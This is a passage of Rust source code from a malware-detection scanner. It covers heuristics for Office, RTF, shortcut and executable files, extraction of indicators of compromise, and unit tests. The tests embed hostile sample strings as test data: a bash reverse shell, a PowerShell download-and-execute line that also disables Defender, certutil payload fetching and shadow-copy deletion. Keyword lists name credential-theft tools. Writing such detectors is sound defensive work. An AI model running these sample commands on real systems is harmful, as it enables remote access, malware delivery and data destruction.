                        .desc("The RTF document embeds an OLE object, the carrier for exploits such as CVE-2017-11882 and CVE-2018-0802.")
                        .evidence("objdata")
                        .mitre(&["T1204.002", "T1203"]),
                );
            }
            if has("\\pict") && has("\\objdata") {
                out.push(
                    Finding::new("RTF.PICT_OBJECT", "RTF object hidden in picture", 20, Category::Evasion)
                        .desc("An OLE object is combined with a picture, a technique used to hide exploits from static scanners."),
                );
            }
        }
        FileKind::Ole => {
            let mut hits = Vec::new();
            for p in ["_vba_project", "macros", "vba", "equation.3", "package"] {
                if has(p) {
                    hits.push(p.to_string());
                }
            }
            if has("_vba_project") || has("vba") {
                out.push(
                    Finding::new("OLE.MACRO", "Office document with macros", 45, Category::Script)
                        .desc("The document contains a VBA macro project. Macros are a leading initial access vector.")
                        .evidence(hits.join(", "))
                        .mitre(&["T1059.005", "T1204.002"]),
                );
            }
            if has("equation.3") {
                out.push(
                    Finding::new("OLE.EQUATION", "Equation Editor object", 60, Category::Script)
                        .desc("The document embeds a Microsoft Equation object, the target of the CVE-2017-11882 and CVE-2018-0802 exploits.")
                        .evidence("Equation.3")
                        .mitre(&["T1203"]),
                );
            }
        }
        FileKind::OfficeOpenXml => {
            if has("vbaproject.bin") || has("macrosheets") || has("xlm") {
                out.push(
                    Finding::new("OOXML.MACRO", "Office document with macros", 45, Category::Script)
                        .desc("The Office document contains a macro project or Excel 4.0 macro sheets.")
                        .evidence("vbaProject.bin")
                        .mitre(&["T1059.005", "T1204.002"]),
                );
            }
        }
        FileKind::Lnk => {
            let text = String::from_utf8_lossy(&data[..data.len().min(1 << 20)]).to_ascii_lowercase();
            let mut hits = Vec::new();
            for p in ["powershell", "cmd.exe", "mshta", "rundll32", "wscript", "cscript", "certutil", "bitsadmin", "regsvr32", "wmic", "http://", "https://", "\\\\"] {
                if text.contains(p) {
                    hits.push(p.to_string());
                }
            }
            if !hits.is_empty() {
                out.push(
                    Finding::new("LNK.COMMAND", "Shortcut launches a command", 45, Category::Script)
                        .desc("The shortcut's target or arguments launch a command interpreter, script host or remote address, the standard lure used to start a RAT.")
                        .evidence(hits.join(", "))
                        .mitre(&["T1204.001", "T1218"]),
                );
            }
        }
        _ => {}
    }
    out
}

/// Raw blobs: shellcode-like or embedded executables.
fn blob_findings(data: &[u8]) -> Vec<Finding> {
    let mut out = Vec::new();
    if data.len() > 0x40 {
        if let Some(off) = cstrings::find_bytes(data, b"MZ") {
            if off > 0 && data.len() > off + 0x40 {
                let e = u32::from_le_bytes([data[off + 0x3c], data[off + 0x3d], data[off + 0x3e], data[off + 0x3f]]) as usize;
                if data.get(off + e..off + e + 4) == Some(b"PE\0\0") {
                    out.push(
                        Finding::new("BLOB.EMBEDDED_PE", "Embedded PE image", 30, Category::Structural)
                            .desc("A Windows executable is embedded inside a file that is not itself an executable.")
                            .evidence(format!("offset 0x{:x}", off))
                            .mitre(&["T1027.009"]),
                    );
                }
            }
        }
    }
    if data.len() >= 64 && entropy::shannon(data) > 7.5 && !cstrings::looks_like_text(data) {
        out.push(
            Finding::new("BLOB.HIGH_ENTROPY", "High-entropy blob", 15, Category::Obfuscation)
                .desc("The file is close to random, so it is compressed, encrypted or obfuscated.")
                .evidence(format!("entropy {:.2}", entropy::shannon(data))),
        );
    }
    out
}

// ---------------------------------------------------------------------------
// Indicators of compromise
// ---------------------------------------------------------------------------

const BENIGN_DOMAINS: &[&str] = &[
    "microsoft.com", "windows.com", "windowsupdate.com", "msftncsi.com", "google.com", "googleapis.com", "gstatic.com",
    "apple.com", "mozilla.org", "w3.org", "schema.org", "schemas.microsoft.com", "example.com", "example.org",
    "example.net", "github.com", "githubusercontent.com", "digicert.com", "verisign.com", "symantec.com",
    "globalsign.com", "sectigo.com", "letsencrypt.org", "openssl.org", "ietf.org", "adobe.com", "java.com",
    "oracle.com", "ubuntu.com", "debian.org", "kernel.org", "gnu.org", "python.org", "rust-lang.org", "crates.io",
    "localhost", "sourceforge.net", "apache.org", "xml.org", "iana.org", "icann.org", "cloudflare.com", "akamai.net",
];

fn is_host_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-' | b':' | b'/' | b'_')
}

fn is_benign_domain(d: &str) -> bool {
    let d = d.to_ascii_lowercase();
    BENIGN_DOMAINS.iter().any(|b| d == *b || d.ends_with(&format!(".{}", b)))
}

/// Harvest indicators of compromise from raw bytes.
pub fn extract_iocs(data: &[u8]) -> Vec<Ioc> {
    let sample = &data[..data.len().min(32 << 20)];
    let mut out: Vec<Ioc> = Vec::new();
    let mut seen: HashSet<(u8, String)> = HashSet::new();
    let mut add = |kind: IocKind, value: String, context: &str, confidence: u8, out: &mut Vec<Ioc>| {
        let key = (kind as u8, value.to_ascii_lowercase());
        if seen.insert(key) {
            out.push(Ioc::new(kind, value, context, confidence));
        }
    };

    let mut url_hosts: HashSet<String> = HashSet::new();
    for u in cstrings::find_urls_in_bytes(sample) {
        if let Some(rest) = u.split_once("://").map(|x| x.1) {
            let host = rest.split('/').next().unwrap_or("").split('@').next_back().unwrap_or("").split(':').next().unwrap_or("");
            if !host.is_empty() {
                url_hosts.insert(host.to_ascii_lowercase());
            }
        }
        add(IocKind::Url, u, "url", 75, &mut out);
    }
    for (ip, port) in cstrings::find_ipv4_port_in_bytes(sample) {
        let addr: Option<cip::IpAddr> = ip.parse().ok();
        let c = match addr {
            Some(a) if cip::is_loopback(&a) => 20,
            Some(a) if cip::is_private(&a) => 45,
            _ => 80,
        };
        add(IocKind::Ip, format!("{}:{}", ip, port), "endpoint", c, &mut out);
        add(IocKind::Port, port.to_string(), "port", c, &mut out);
    }
    // bash reverse shells use /dev/tcp/<host>/<port>.
    let mut p = 0usize;
    while let Some(rel) = cstrings::find_bytes(&sample[p..], b"/dev/tcp/") {
        let start = p + rel + 9;
        let rest = &sample[start..sample.len().min(start + 300)];
        let end = rest.iter().position(|b| !is_host_byte(*b)).unwrap_or(rest.len());
        let token = String::from_utf8_lossy(&rest[..end]);
        let mut parts = token.split('/');
        if let (Some(host), Some(port)) = (parts.next(), parts.next()) {
            if let Ok(port) = port.parse::<u16>() {
                add(IocKind::Ip, format!("{}:{}", host, port), "/dev/tcp endpoint", 90, &mut out);
                add(IocKind::Port, port.to_string(), "port", 90, &mut out);
            }
        }
        p = start;
        if p >= sample.len() {
            break;
        }
    }
    for ip in cstrings::find_ipv4_in_bytes(sample) {
        let addr: Option<cip::IpAddr> = ip.parse().ok();
        let c = match addr {
            Some(a) if cip::is_loopback(&a) => 15,
            Some(a) if cip::is_private(&a) => 40,
            _ => 70,
        };
        add(IocKind::Ip, ip, "address", c, &mut out);
    }
    for d in cstrings::find_domains_in_bytes(sample) {
        if url_hosts.contains(&d) || is_benign_domain(&d) {
            continue;
        }
        add(IocKind::Domain, d, "domain", 60, &mut out);
    }

    // Textual indicators from extracted strings.
    let mut strings: Vec<String> = cstrings::extract_ascii(sample, 5, 40_000).into_iter().map(|(_, s)| s).collect();
    strings.extend(cstrings::extract_utf16(sample, 5, 20_000).into_iter().map(|(_, s)| s));
    let mut budget = 200_000usize;
    for s in &strings {
        // Indicators are individual tokens; split on whitespace and on the
        // punctuation that separates values in code and configuration.
        for raw in s.split(|c: char| c.is_whitespace() || "\"',;()<>|=[]{}*?".contains(c)) {
            if budget == 0 {
                break;
            }
            budget -= 1;
            let s = raw.trim_end_matches([':', '.']);
            if s.len() < 4 {
                continue;
            }
            let l = s.to_ascii_lowercase();
            if (l.starts_with("global\\") || l.starts_with("local\\") || l.contains("_mutex") || l.contains("mutex_")) && s.len() < 120 {
                add(IocKind::Mutex, s.to_string(), "mutex", 65, &mut out);
            }
            if l.starts_with("hkcu\\") || l.starts_with("hklm\\") || l.starts_with("hkey_") {
                add(IocKind::Registry, s.to_string(), "registry", 55, &mut out);
            }
            if (l.starts_with("c:\\users\\")
                || l.starts_with("%appdata%\\")
                || l.starts_with("%temp%\\")
                || l.starts_with("%localappdata%\\")
                || l.starts_with("/tmp/")
                || l.starts_with("/var/tmp/")
                || l.starts_with("/dev/shm/"))
                && s.len() < 260
            {
                add(IocKind::File, s.to_string(), "path", 40, &mut out);
            }
            if let Some(at) = s.find('@') {
                let user = &s[..at];
                let dom = &s[at + 1..];
                if !user.is_empty()
                    && dom.contains('.')
                    && dom.len() >= 4
                    && dom.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
                    && user.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '_' || c == '-')
                    && !is_benign_domain(dom)
                {
                    add(IocKind::Email, s.to_string(), "email", 40, &mut out);
                }
            }
            // Bitcoin addresses.
            if (13..=34).contains(&s.len())
                && (s.starts_with('1') || s.starts_with('3'))
                && s[1..].chars().all(|c| c.is_ascii_alphanumeric() && !"0OIl".contains(c))
                && s[1..].chars().any(|c| c.is_ascii_uppercase())
                && s[1..].chars().any(|c| c.is_ascii_lowercase())
                && s[1..].chars().any(|c| c.is_ascii_digit())
            {
                add(IocKind::Other, s.to_string(), "bitcoin address", 50, &mut out);
            }
        }
    }
    out.sort_by(|a, b| b.confidence.cmp(&a.confidence).then_with(|| a.value.cmp(&b.value)));
    out.truncate(200);
    out
}

const INTERESTING: &[&str] = &[
    "cmd.exe", "powershell", "/bin/sh", "whoami", "systeminfo", "tasklist", "ipconfig", "netstat", "schtasks", "reg add",
    "vssadmin", "mimikatz", "lsass", "keylogger", "screenshot", "webcam", "mutex", "password", "cookie", "wallet",
    "startup", "\\run", "crontab", "base64", "socket", "connect", "download", "upload", "shell", "remote", "plugin",
    "botnet", "ddos", "ransom", "encrypt", "decrypt", "autorun", "hidden", "inject", "hook", "persist", "bypass",
];

/// A small, readable sample of strings for reports and the GUI.
pub fn interesting_strings(data: &[u8], iocs: &[Ioc]) -> Vec<String> {
    let sample = &data[..data.len().min(16 << 20)];
    let mut all: Vec<String> = cstrings::extract_ascii(sample, 6, 60_000).into_iter().map(|(_, s)| s).collect();
    all.extend(cstrings::extract_utf16(sample, 6, 30_000).into_iter().map(|(_, s)| s));
    let mut out: Vec<String> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    for i in iocs.iter().filter(|i| matches!(i.kind, IocKind::Url | IocKind::Mutex | IocKind::Domain | IocKind::Ip)) {
        if seen.insert(i.value.clone()) {
            out.push(i.value.clone());
        }
        if out.len() >= 10 {
            break;
        }
    }
    for s in all {
        if out.len() >= 24 {
            break;
        }
        if s.len() > 160 {
            continue;
        }
        let l = s.to_ascii_lowercase();
        if INTERESTING.iter().any(|k| l.contains(k)) && seen.insert(s.clone()) {
            out.push(s);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::selftest::{generate_samples, PeBuilder};
    use crate::scan::filetype;
    use crate::scan::pe;
    use std::path::PathBuf;

    fn input<'a>(data: &'a [u8], path: &'a Path, kind: FileKind, script: Option<Lang>, pe: Option<&'a PeFile>) -> HeuristicInput<'a> {
        HeuristicInput { data, path, kind, script, pe, elf: None, macho: None, dotnet: None }
    }

    #[test]
    fn capability_patterns_are_sane() {
        let db = cap_db();
        assert_eq!(db.pats.len(), db.ac.pattern_count());
        assert!(db.pats.len() > 300);
        let mut ids = HashSet::new();
        for c in CAPS {
            assert!(ids.insert(c.id), "duplicate capability id {}", c.id);
            assert!(!c.tokens.is_empty() || !c.phrases.is_empty());
        }
    }

    #[test]
    fn token_boundaries() {
        // "connect" must not match inside "disconnect" or "reconnect".
        let hits = scan_caps(b"disconnect reconnect socket_thing");
        let ci = CAPS.iter().position(|c| c.id == "NET.CLIENT").unwrap();
        assert!(hits.tokens[ci].is_empty());
        let hits = scan_caps(b"x WSAStartup y socket z connect");
        assert!(hits.tokens[ci].len() >= 3);
        assert!(boundary_ok(b" socket", 7, 6, false));
        assert!(!boundary_ok(b"asocket", 7, 6, false));
        // Wide form.
        let mut wide = Vec::new();
        for b in b"GetAsyncKeyState" {
            wide.push(*b);
            wide.push(0);
        }
        let hits = scan_caps(&wide);
        let ki = CAPS.iter().position(|c| c.id == "KEYLOG.HOOK").unwrap();
        assert_eq!(hits.tokens[ki].len(), 1);
    }

    #[test]
    fn injection_and_keylog_combo() {
        let data = PeBuilder::new()
            .import("KERNEL32.dll", &["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "OpenProcess"])
            .import("USER32.dll", &["SetWindowsHookExA", "GetAsyncKeyState"])
            .build();
        let pe = pe::parse(&data).unwrap();
        let path = PathBuf::from("/tmp/x.exe");
        let out = analyze(&input(&data, &path, FileKind::Pe, None, Some(&pe)));
        let ids: Vec<&str> = out.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(ids.contains(&"INJECT.REMOTE_THREAD"), "{:?}", ids);
        assert!(ids.contains(&"KEYLOG.HOOK"), "{:?}", ids);
        let inj = out.findings.iter().find(|f| f.id == "INJECT.REMOTE_THREAD").unwrap();
        assert_eq!(inj.category, Category::Injection);
        assert!(inj.evidence.iter().any(|e| e.contains("CreateRemoteThread")));
    }

    #[test]
    fn benign_pe_has_few_findings() {
        let data = PeBuilder::new()
            .section(".rdata", 0xC000_0040, b"The quick brown fox jumps over the lazy dog.\0".to_vec())
            .import("KERNEL32.dll", &["Sleep", "GetTickCount"])
            .build();
        let pe = pe::parse(&data).unwrap();
        let path = PathBuf::from("/home/user/app.exe");
        let out = analyze(&input(&data, &path, FileKind::Pe, None, Some(&pe)));
        let score: u32 = crate::scan::models::compute_score(&out.findings);
        assert!(score < crate::scan::models::SCORE_SUSPICIOUS, "{:?}", out.findings.iter().map(|f| &f.id).collect::<Vec<_>>());
    }

    #[test]
    fn masquerading_and_paths() {
        let data = PeBuilder::new().build();
        let pe = pe::parse(&data).unwrap();
        let path = PathBuf::from("C:\\Users\\bob\\Downloads\\svchost.exe");
        let out = analyze(&input(&data, &path, FileKind::Pe, None, Some(&pe)));
        let ids: Vec<&str> = out.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(ids.contains(&"PATH.SYSTEM_NAME"));
        assert!(ids.contains(&"PE.SYSTEM.FAKE"));
        assert!(ids.contains(&"PATH.SUSPICIOUS_LOCATION"));

        let p2 = PathBuf::from("C:\\Users\\bob\\invoice.pdf.exe");
        let out = analyze(&input(&data, &p2, FileKind::Pe, None, Some(&pe)));
        assert!(out.findings.iter().any(|f| f.id == "PATH.DOUBLE_EXTENSION"));

        let p3 = PathBuf::from("/tmp/\u{202e}fdp.exe");
        let out = analyze(&input(&data, &p3, FileKind::Pe, None, Some(&pe)));
        assert!(out.findings.iter().any(|f| f.id == "PATH.RLO"));
    }

    #[test]
    fn structural_anomalies() {
        let mut b = PeBuilder::new().timestamp(0);
        b = b.section("weird", 0xE000_0020, vec![0x41; 0x400]);
        let mut data = b.build();
        data.extend_from_slice(&vec![0x41u8; 2 << 20]);
        let pe = pe::parse(&data).unwrap();
        let path = PathBuf::from("/opt/app.exe");
        let out = analyze(&input(&data, &path, FileKind::Pe, None, Some(&pe)));
        let ids: Vec<&str> = out.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(ids.contains(&"PE.TIMESTAMP.INVALID"));
        assert!(ids.contains(&"PE.SECTION.WX"));
        assert!(ids.contains(&"PE.SECTION.NAMES"));
        assert!(ids.contains(&"PE.OVERLAY.LARGE"));
    }

    #[test]
    fn powershell_script_rules() {
        let data = b"$c = New-Object Net.WebClient; IEX $c.DownloadString('http://x/y'); Set-MpPreference -DisableRealtimeMonitoring $true";
        let path = PathBuf::from("a.ps1");
        let out = analyze(&input(data, &path, FileKind::Script, Some(Lang::PowerShell), None));
        let ids: Vec<&str> = out.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(ids.contains(&"PS.IEX"));
        assert!(ids.contains(&"PS.DOWNLOAD"));
        assert!(ids.contains(&"PS.DEFENDER_TAMPER"));
        assert!(out.iocs.iter().any(|i| i.kind == IocKind::Url && i.value == "http://x/y"));
        assert!(out.strings.iter().any(|s| s.contains("DownloadString")));
    }

    #[test]
    fn shell_and_batch_rules() {
        let data = b"#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n";
        let path = PathBuf::from("x.sh");
        let out = analyze(&input(data, &path, FileKind::Script, Some(Lang::Bash), None));
        assert!(out.findings.iter().any(|f| f.id == "SH.REVERSE"));
        assert!(out.iocs.iter().any(|i| i.value == "198.51.100.7:4444"));

        let data = b"@echo off\r\ncertutil -urlcache -split -f http://x/y.exe %TEMP%\\y.exe\r\nvssadmin delete shadows /all /quiet\r\n";
        let out = analyze(&input(data, &path, FileKind::Script, Some(Lang::Batch), None));
        let ids: Vec<&str> = out.findings.iter().map(|f| f.id.as_str()).collect();
        assert!(ids.contains(&"BAT.CERTUTIL"));
        assert!(ids.contains(&"BAT.VSS"));
    }

    #[test]
    fn utf16_script_is_decoded() {
        let mut data = vec![0xFF, 0xFE];
        for u in "Invoke-Mimikatz".encode_utf16() {
            data.extend_from_slice(&u.to_le_bytes());
        }
        let path = PathBuf::from("x.ps1");
        let out = analyze(&input(&data, &path, FileKind::Script, Some(Lang::PowerShell), None));
        assert!(out.findings.iter().any(|f| f.id == "PS.MIMIKATZ"));
    }

    #[test]
    fn obfuscation_and_base64_payload() {
        let payload = format!("powershell -nop -w hidden -enc {}", "A".repeat(200));
        let blob = cstrings::base64_encode(payload.as_bytes());
        let script = format!("$a = \"{}\"; iex $a", blob);
        let path = PathBuf::from("x.ps1");
        let out = analyze(&input(script.as_bytes(), &path, FileKind::Script, Some(Lang::PowerShell), None));
        assert!(out.findings.iter().any(|f| f.id == "SCRIPT.BASE64_PAYLOAD"));
        // An empty string repeated is still empty, so build the run directly.
        let noisy = format!("Write-Host x`{}", "`".repeat(60));
        let out = analyze(&input(noisy.as_bytes(), &path, FileKind::Script, Some(Lang::PowerShell), None));
        assert!(out.findings.iter().any(|f| f.id == "SCRIPT.OBFUSCATED"));
    }

    #[test]
    fn ioc_extraction() {
        let data = b"http://c2.example.test:8080/gate.php Global\\AsyncMutex_1 HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run 203.0.113.5:4444 bob@evil.example c:\\users\\bob\\appdata\\roaming\\x.exe 1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa";
        let iocs = extract_iocs(data);
        let has = |k: IocKind, v: &str| iocs.iter().any(|i| i.kind == k && i.value == v);
        assert!(has(IocKind::Url, "http://c2.example.test:8080/gate.php"));
        assert!(has(IocKind::Ip, "203.0.113.5:4444"));
        assert!(has(IocKind::Mutex, "Global\\AsyncMutex_1"));
        assert!(has(IocKind::Registry, "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"));
        assert!(has(IocKind::File, "c:\\users\\bob\\appdata\\roaming\\x.exe"));
        assert!(has(IocKind::Email, "bob@evil.example"));
        assert!(has(IocKind::Other, "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa"));
        // Benign domains and loopback addresses are dropped or scored low.
        let data = b"https://www.microsoft.com/x http://localhost/y 127.0.0.1";
        let iocs = extract_iocs(data);
        assert!(!iocs.iter().any(|i| i.kind == IocKind::Domain));
        assert!(iocs.iter().any(|i| i.value == "127.0.0.1" && i.confidence <= 20));
    }

    #[test]
    fn documents() {
        let pdf = b"%PDF-1.7\n/OpenAction << /S /JavaScript /JS (app.alert(1)) >>\n";
        let path = PathBuf::from("a.pdf");
        let out = analyze(&input(pdf, &path, FileKind::Pdf, None, None));
        assert!(out.findings.iter().any(|f| f.id == "PDF.JAVASCRIPT"));

        let rtf = b"{\\rtf1\\ansi{\\object\\objdata 0102030405}";
        let out = analyze(&input(rtf, &path, FileKind::Rtf, None, None));
        assert!(out.findings.iter().any(|f| f.id == "RTF.OBJECT"));

        let ole = b"\xD0\xCF\x11\xE0\xA1\xB1\x1A\xE1_VBA_PROJECT_CUR Equation.3";
        let out = analyze(&input(ole, &path, FileKind::Ole, None, None));
        assert!(out.findings.iter().any(|f| f.id == "OLE.MACRO"));
        assert!(out.findings.iter().any(|f| f.id == "OLE.EQUATION"));
    }

    #[test]
    fn trusted_system_directories_are_recognised() {
        assert!(in_trusted_system_dir(Path::new("/usr/bin/bash")));
        assert!(in_trusted_system_dir(Path::new("/usr/sbin/sshd")));
        assert!(in_trusted_system_dir(Path::new("/usr/lib/x86_64-linux-gnu/libc.so.6")));
        assert!(in_trusted_system_dir(Path::new("C:\\Windows\\System32\\svchost.exe")));
        assert!(in_trusted_system_dir(Path::new("c:/windows/syswow64/kernel32.dll")));
        assert!(in_trusted_system_dir(Path::new("/System/Library/CoreServices/Finder.app")));
        // The directory has to be the root of the path.
        assert!(!in_trusted_system_dir(Path::new("/home/bob/Downloads/usr/bin/payload")));
        assert!(!in_trusted_system_dir(Path::new("/usr/local/bin/tool")));
        assert!(!in_trusted_system_dir(Path::new("/opt/app/bin/x")));
        assert!(!in_trusted_system_dir(Path::new("C:\\Users\\bob\\System32\\svchost.exe")));
        // Windows may be installed on any drive.
        assert!(in_trusted_system_dir(Path::new("D:\\Windows\\System32\\x.exe")));
    }

    #[test]
    fn system_binaries_are_not_judged_by_their_apis() {
        // What every system utility does: start processes, open sockets.
        let data = b"fork execve system popen socket connect send recv getaddrinfo http:// whoami /bin/sh";
        let ids = |path: &str| -> Vec<String> {
            let p = PathBuf::from(path);
            analyze(&input(data, &p, FileKind::Elf, None, None)).findings.iter().map(|f| f.id.clone()).collect()
        };
        let outside = ids("/home/bob/bin/tool");
        assert!(outside.contains(&"RAT.SHELL".to_string()), "{:?}", outside);
        assert!(outside.contains(&"NET.CLIENT".to_string()), "{:?}", outside);
        assert!(outside.contains(&"ELF.REVERSE_SHELL".to_string()), "{:?}", outside);
        assert!(ids("/usr/bin/tool").is_empty());
    }

    #[test]
    fn system_scripts_keep_only_the_specific_findings() {
        let admin = b"#!/bin/sh\n# rotate logs, then mail the result\nbase64 -d < /tmp/x\ncrontab -l\n";
        let p = PathBuf::from("/usr/sbin/rotate");
        let ids: Vec<String> = analyze(&input(admin, &p, FileKind::Script, Some(Lang::Bash), None))
            .findings
            .iter()
            .map(|f| f.id.clone())
            .collect();
        assert!(ids.is_empty(), "{:?}", ids);

        // A reverse shell in a system script is still a reverse shell.
        let shell = b"#!/bin/sh\nbash -i >& /dev/tcp/198.51.100.7/4444 0>&1\n";
        let ids: Vec<String> = analyze(&input(shell, &p, FileKind::Script, Some(Lang::Bash), None))
            .findings
            .iter()
            .map(|f| f.id.clone())
            .collect();
        assert!(ids.contains(&"SH.REVERSE".to_string()), "{:?}", ids);
    }

    #[test]
    fn generated_samples_trigger_heuristics() {
        // A directory that is not itself a suspicious location.
        let dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("target")
            .join(format!("wraith-heur-{}", crate::core::rng::hex_id(6)));
        let samples = generate_samples(&dir).unwrap();
        let expected: &[(&str, &[&str])] = &[
            ("injector_sim.exe", &["INJECT.REMOTE_THREAD", "KEYLOG.HOOK"]),
            ("njRAT_sim.exe", &["KEYLOG.HOOK"]),
            ("stage.ps1", &["PS.IEX", "PS.DOWNLOAD", "PS.ENCODED"]),
            ("revshell.sh", &["SH.REVERSE"]),
            ("dropper.vbs", &["VBS.SHELL", "VBS.HTTP"]),
            ("updater.bat", &["BAT.CERTUTIL", "BAT.REG_RUN"]),
            ("svchost.exe", &["PATH.SYSTEM_NAME", "PE.SYSTEM.FAKE"]),
        ];
        for s in &samples {
            let data = std::fs::read(&s.path).unwrap();
            let ft = filetype::detect(&data, &s.path);
            let pe = if ft.kind == FileKind::Pe { pe::parse(&data) } else { None };
            let out = analyze(&input(&data, &s.path, ft.kind, ft.script, pe.as_ref()));
            let ids: Vec<&str> = out.findings.iter().map(|f| f.id.as_str()).collect();
            if s.expect == crate::selftest::Expect::Clean {
                let score = crate::scan::models::compute_score(&out.findings);
                assert!(score < 40, "{:?} scored {}: {:?}", s.path, score, ids);
            }
            if let Some((_, want)) = expected.iter().find(|(name, _)| s.path.file_name().map_or(false, |f| f == *name)) {
                for id in want.iter() {
                    assert!(ids.contains(id), "{:?} expected {} in {:?}", s.path, id, ids);
                }
            }
        }
        let _ = std::fs::remove_dir_all(&dir);
    }
}
